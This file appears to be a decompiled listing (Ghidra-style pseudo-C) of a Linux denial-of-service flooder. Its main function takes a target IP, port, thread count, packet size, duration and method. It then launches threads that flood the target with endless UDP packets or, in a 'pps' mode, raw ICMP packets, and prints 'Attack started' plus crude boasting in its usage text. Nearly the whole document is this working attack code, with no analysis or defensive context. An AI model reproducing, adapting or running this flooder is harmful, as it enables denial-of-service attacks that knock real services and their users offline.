#include "out.h"



int _init(EVP_PKEY_CTX *ctx)

{
  int iVar1;
  
  iVar1 = __gmon_start__();
  return iVar1;
}



void FUN_00101020(void)

{
  (*(code *)(undefined *)0x0)();
  return;
}



void FUN_001011c0(void)

{
  __cxa_finalize();
  return;
}



// WARNING: Unknown calling convention -- yet parameter storage is locked

char * getenv(char *__name)

{
  char *pcVar1;
  
  pcVar1 = getenv(__name);
  return pcVar1;
}



// WARNING: Unknown calling convention -- yet parameter storage is locked

void free(void *__ptr)

{
  free(__ptr);
  return;
}



// WARNING: Unknown calling convention -- yet parameter storage is locked

int putchar(int __c)

{
  int iVar1;
  
  iVar1 = putchar(__c);
  return iVar1;
}



// WARNING: Unknown calling convention -- yet parameter storage is locked

int pthread_create(pthread_t *__newthread,pthread_attr_t *__attr,__start_routine *__start_routine,
                  void *__arg)

{
  int iVar1;
  
  iVar1 = pthread_create(__newthread,__attr,__start_routine,__arg);
  return iVar1;
}



// WARNING: Unknown calling convention -- yet parameter storage is locked

int puts(char *__s)

{
  int iVar1;
  
  iVar1 = puts(__s);
  return iVar1;
}



// WARNING: Unknown calling convention -- yet parameter storage is locked

int setenv(char *__name,char *__value,int __replace)

{
  int iVar1;
  
  iVar1 = setenv(__name,__value,__replace);
  return iVar1;
}



// WARNING: Unknown calling convention -- yet parameter storage is locked

__pid_t getpid(void)

{
  __pid_t _Var1;
  
  _Var1 = getpid();
  return _Var1;
}



// WARNING: Unknown calling convention -- yet parameter storage is locked

size_t strlen(char *__s)

{
  size_t sVar1;
  
  sVar1 = strlen(__s);
  return sVar1;
}



void __stack_chk_fail(void)

{
                    // WARNING: Subroutine does not return
  __stack_chk_fail();
}



// WARNING: Unknown calling convention -- yet parameter storage is locked

uint16_t htons(uint16_t __hostshort)

{
  uint16_t uVar1;
  
  uVar1 = htons(__hostshort);
  return uVar1;
}



// WARNING: Unknown calling convention -- yet parameter storage is locked

int printf(char *__format,...)

{
  int iVar1;
  
  iVar1 = printf(__format);
  return iVar1;
}



// WARNING: Unknown calling convention -- yet parameter storage is locked

void * memset(void *__s,int __c,size_t __n)

{
  void *pvVar1;
  
  pvVar1 = memset(__s,__c,__n);
  return pvVar1;
}



// WARNING: Unknown calling convention -- yet parameter storage is locked

ssize_t sendto(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t __addr_len)

{
  ssize_t sVar1;
  
  sVar1 = sendto(__fd,__buf,__n,__flags,__addr,__addr_len);
  return sVar1;
}



// WARNING: Unknown calling convention -- yet parameter storage is locked

int close(int __fd)

{
  int iVar1;
  
  iVar1 = close(__fd);
  return iVar1;
}



// WARNING: Unknown calling convention -- yet parameter storage is locked

int strcmp(char *__s1,char *__s2)

{
  int iVar1;
  
  iVar1 = strcmp(__s1,__s2);
  return iVar1;
}



// WARNING: Unknown calling convention -- yet parameter storage is locked

int fprintf(FILE *__stream,char *__format,...)

{
  int iVar1;
  
  iVar1 = fprintf(__stream,__format);
  return iVar1;
}



// WARNING: Unknown calling convention -- yet parameter storage is locked

int inet_pton(int __af,char *__cp,void *__buf)

{
  int iVar1;
  
  iVar1 = inet_pton(__af,__cp,__buf);
  return iVar1;
}



// WARNING: Unknown calling convention -- yet parameter storage is locked

time_t time(time_t *__timer)

{
  time_t tVar1;
  
  tVar1 = time(__timer);
  return tVar1;
}



// WARNING: Unknown calling convention -- yet parameter storage is locked

void pthread_exit(void *__retval)

{
                    // WARNING: Subroutine does not return
  pthread_exit(__retval);
}



// WARNING: Unknown calling convention -- yet parameter storage is locked

void * malloc(size_t __size)

{
  void *pvVar1;
  
  pvVar1 = malloc(__size);
  return pvVar1;
}



// WARNING: Unknown calling convention -- yet parameter storage is locked

void perror(char *__s)

{
  perror(__s);
  return;
}



// WARNING: Unknown calling convention -- yet parameter storage is locked

int pthread_join(pthread_t __th,void **__thread_return)

{
  int iVar1;
  
  iVar1 = pthread_join(__th,__thread_return);
  return iVar1;
}



// WARNING: Unknown calling convention -- yet parameter storage is locked

int atoi(char *__nptr)

{
  int iVar1;
  
  iVar1 = atoi(__nptr);
  return iVar1;
}



// WARNING: Unknown calling convention -- yet parameter storage is locked

int rand(void)

{
  int iVar1;
  
  iVar1 = rand();
  return iVar1;
}



// WARNING: Unknown calling convention -- yet parameter storage is locked

int socket(int __domain,int __type,int __protocol)

{
  int iVar1;
  
  iVar1 = socket(__domain,__type,__protocol);
  return iVar1;
}



void processEntry _start(undefined8 param_1,undefined8 param_2)

{
  undefined1 auStack_8 [8];
  
  __libc_start_main(main,param_2,&stack0x00000008,__libc_csu_init,__libc_csu_fini,param_1,auStack_8)
  ;
  do {
                    // WARNING: Do nothing block with infinite loop
  } while( true );
}



// WARNING: Removing unreachable block (ram,0x001013a3)
// WARNING: Removing unreachable block (ram,0x001013af)

void deregister_tm_clones(void)

{
  return;
}



// WARNING: Removing unreachable block (ram,0x001013e4)
// WARNING: Removing unreachable block (ram,0x001013f0)

void register_tm_clones(void)

{
  return;
}



void __do_global_dtors_aux(void)

{
  if (completed_8061 != '\0') {
    return;
  }
  FUN_001011c0(__dso_handle);
  deregister_tm_clones();
  completed_8061 = 1;
  return;
}



void frame_dummy(void)

{
  register_tm_clones();
  return;
}



uint checksum(ushort *param_1,int param_2)

{
  uint uVar1;
  long in_FS_OFFSET;
  int local_34;
  uint local_1c;
  ushort *local_18;
  
  local_1c = 0;
  local_18 = param_1;
  for (local_34 = param_2; 1 < local_34; local_34 = local_34 + -2) {
    local_1c = local_1c + *local_18;
    local_18 = local_18 + 1;
  }
  if (local_34 == 1) {
    local_1c = local_1c + (byte)*local_18;
  }
  uVar1 = (local_1c & 0xffff) + (local_1c >> 0x10);
  if (*(long *)(in_FS_OFFSET + 0x28) != *(long *)(in_FS_OFFSET + 0x28)) {
                    // WARNING: Subroutine does not return
    __stack_chk_fail();
  }
  return ~(uVar1 + (uVar1 >> 0x10));
}



undefined8 icmp_attack(char *param_1)

{
  int __fd;
  __pid_t _Var1;
  int iVar2;
  long in_FS_OFFSET;
  sockaddr local_68;
  undefined1 local_58;
  undefined1 local_57;
  undefined2 local_56;
  undefined2 local_54;
  undefined2 local_52;
  long local_10;
  
  local_10 = *(long *)(in_FS_OFFSET + 0x28);
  memset(&local_68,0,0x10);
  local_68.sa_family = 2;
  inet_pton(2,param_1,local_68.sa_data + 2);
  __fd = socket(2,3,1);
  if (-1 < __fd) {
    do {
      memset(&local_58,0,0x40);
      local_58 = 3;
      local_57 = 0;
      _Var1 = getpid();
      local_54 = (undefined2)_Var1;
      iVar2 = rand();
      local_52 = (undefined2)iVar2;
      local_56 = checksum(&local_58,8);
      sendto(__fd,&local_58,8,0,&local_68,0x10);
    } while( true );
  }
  perror("Socket error");
  if (local_10 != *(long *)(in_FS_OFFSET + 0x28)) {
                    // WARNING: Subroutine does not return
    __stack_chk_fail();
  }
  return 0;
}



void send_udp_packets(sockaddr *param_1)

{
  int __fd;
  int iVar1;
  int iVar2;
  char *pcVar3;
  void *__buf;
  time_t tVar4;
  ssize_t sVar5;
  time_t tVar6;
  
  __fd = socket(2,2,0);
  if (__fd < 0) {
    perror("Socket creation failed");
                    // WARNING: Subroutine does not return
    pthread_exit((void *)0x0);
  }
  pcVar3 = getenv("BYTES");
  iVar1 = atoi(pcVar3);
  __buf = malloc((long)iVar1);
  tVar4 = time((time_t *)0x0);
  do {
    tVar6 = time((time_t *)0x0);
    pcVar3 = getenv("ATTACK_TIME");
    iVar2 = atoi(pcVar3);
    if ((long)iVar2 <= tVar6 - tVar4) {
      close(__fd);
      free(__buf);
                    // WARNING: Subroutine does not return
      pthread_exit((void *)0x0);
    }
    sVar5 = sendto(__fd,__buf,(long)iVar1,0,param_1,0x10);
  } while (-1 < sVar5);
  perror("Send failed");
  close(__fd);
                    // WARNING: Subroutine does not return
  pthread_exit((void *)0x0);
}



void print_centered(char *param_1)

{
  size_t sVar1;
  int local_18;
  
  sVar1 = strlen(param_1);
  for (local_18 = 0; local_18 < (0x50 - (int)sVar1) / 2; local_18 = local_18 + 1) {
    putchar(0x20);
  }
  printf("%s%s%s\n",&DAT_0010204f,param_1,&DAT_0010204a);
  return;
}



undefined8 main(int param_1,undefined8 *param_2)

{
  pthread_t *ppVar1;
  pthread_t __th;
  long lVar2;
  char *pcVar3;
  int iVar4;
  undefined8 uVar5;
  ulong uVar6;
  undefined8 **ppuVar7;
  long in_FS_OFFSET;
  undefined8 *local_b8;
  int local_ac;
  int local_9c;
  int local_98;
  int local_94;
  int local_90;
  uint local_8c;
  int local_88;
  int local_84;
  undefined *local_80;
  char *local_78;
  char *local_70;
  long local_68;
  undefined1 *local_60;
  undefined2 local_58;
  uint16_t local_56;
  undefined1 local_54 [20];
  long local_40;
  
  ppuVar7 = &local_b8;
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  local_80 = &DAT_00102060;
  local_b8 = param_2;
  local_ac = param_1;
  printf("\x1b[1;31m");
  printf("\x1b[0m");
  print_centered(local_80);
  if (local_ac < 7) {
    puts("\x1b[1;31msexy things takes time to be build.\n\x1b[0m");
    fprintf(stderr,"\x1b[31m%s <ip> <port> <threads> <bytes> <attack_time> <method>\n\x1b[0m",
            *local_b8);
    printf("\x1b[33m\nthe goat improved this shitty script\n\x1b[0m");
    printf("\x1b[33mdont be gay\n\x1b[0m");
    printf("\x1b[34m\nMethod : udp ;3\n\x1b[0m");
    uVar5 = 1;
  }
  else {
    local_78 = (char *)local_b8[1];
    local_90 = atoi((char *)local_b8[2]);
    local_8c = atoi((char *)local_b8[3]);
    local_88 = atoi((char *)local_b8[4]);
    local_84 = atoi((char *)local_b8[5]);
    local_70 = (char *)local_b8[6];
    setenv("BYTES",(char *)local_b8[4],1);
    setenv("ATTACK_TIME",(char *)local_b8[5],1);
    memset(&local_58,0,0x10);
    local_58 = 2;
    local_56 = htons((uint16_t)local_90);
    iVar4 = inet_pton(2,local_78,local_54);
    if (iVar4 < 1) {
      perror("Invalid address or Address not supported");
      uVar5 = 1;
    }
    else {
      printf("\x1b[1;32mAttack started on %s with %d threads.\x1b[0m\n",local_78,(ulong)local_8c);
      local_68 = (long)(int)local_8c + -1;
      uVar6 = (((long)(int)local_8c * 8 + 0xfU) / 0x10) * 0x10;
      for (; ppuVar7 != (undefined8 **)((long)&local_b8 - (uVar6 & 0xfffffffffffff000));
          ppuVar7 = (undefined8 **)((long)ppuVar7 + -0x1000)) {
        *(undefined8 *)((long)ppuVar7 + -8) = *(undefined8 *)((long)ppuVar7 + -8);
      }
      lVar2 = -(ulong)((uint)uVar6 & 0xfff);
      if ((uVar6 & 0xfff) != 0) {
        *(undefined8 *)((long)ppuVar7 + ((ulong)((uint)uVar6 & 0xfff) - 8) + lVar2) =
             *(undefined8 *)((long)ppuVar7 + ((ulong)((uint)uVar6 & 0xfff) - 8) + lVar2);
      }
      pcVar3 = local_70;
      local_60 = (undefined1 *)((long)ppuVar7 + lVar2);
      *(undefined8 *)((long)ppuVar7 + lVar2 + -8) = 0x101ae4;
      iVar4 = strcmp(pcVar3,"pps");
      if (iVar4 == 0) {
        for (local_94 = 0; pcVar3 = local_78, local_94 < (int)local_8c; local_94 = local_94 + 1) {
          ppVar1 = (pthread_t *)(local_60 + (long)local_94 * 8);
          *(undefined8 *)((long)ppuVar7 + lVar2 + -8) = 0x101b24;
          iVar4 = pthread_create(ppVar1,(pthread_attr_t *)0x0,icmp_attack,pcVar3);
          if (iVar4 != 0) {
            *(undefined8 *)((long)ppuVar7 + lVar2 + -8) = 0x101b34;
            perror("Thread creation failed");
            uVar5 = 1;
            goto LAB_00101c01;
          }
        }
      }
      else {
        for (local_98 = 0; local_98 < (int)local_8c; local_98 = local_98 + 1) {
          ppVar1 = (pthread_t *)(local_60 + (long)local_98 * 8);
          *(undefined8 *)((long)ppuVar7 + lVar2 + -8) = 0x101b91;
          iVar4 = pthread_create(ppVar1,(pthread_attr_t *)0x0,send_udp_packets,&local_58);
          if (iVar4 != 0) {
            *(undefined8 *)((long)ppuVar7 + lVar2 + -8) = 0x101ba1;
            perror("Thread creation failed");
            uVar5 = 1;
            goto LAB_00101c01;
          }
        }
      }
      for (local_9c = 0; local_9c < (int)local_8c; local_9c = local_9c + 1) {
        __th = *(pthread_t *)(local_60 + (long)local_9c * 8);
        *(undefined8 *)((long)ppuVar7 + lVar2 + -8) = 0x101be7;
        pthread_join(__th,(void **)0x0);
      }
      uVar5 = 0;
    }
  }
LAB_00101c01:
  if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
    return uVar5;
  }
                    // WARNING: Subroutine does not return
  __stack_chk_fail();
}



void __libc_csu_init(EVP_PKEY_CTX *param_1,undefined8 param_2,undefined8 param_3)

{
  long lVar1;
  
  _init(param_1);
  lVar1 = 0;
  do {
    (*(code *)(&__frame_dummy_init_array_entry)[lVar1])((ulong)param_1 & 0xffffffff,param_2,param_3)
    ;
    lVar1 = lVar1 + 1;
  } while (lVar1 != 1);
  return;
}



void __libc_csu_fini(void)

{
  return;
}



void _fini(void)

{
  return;
}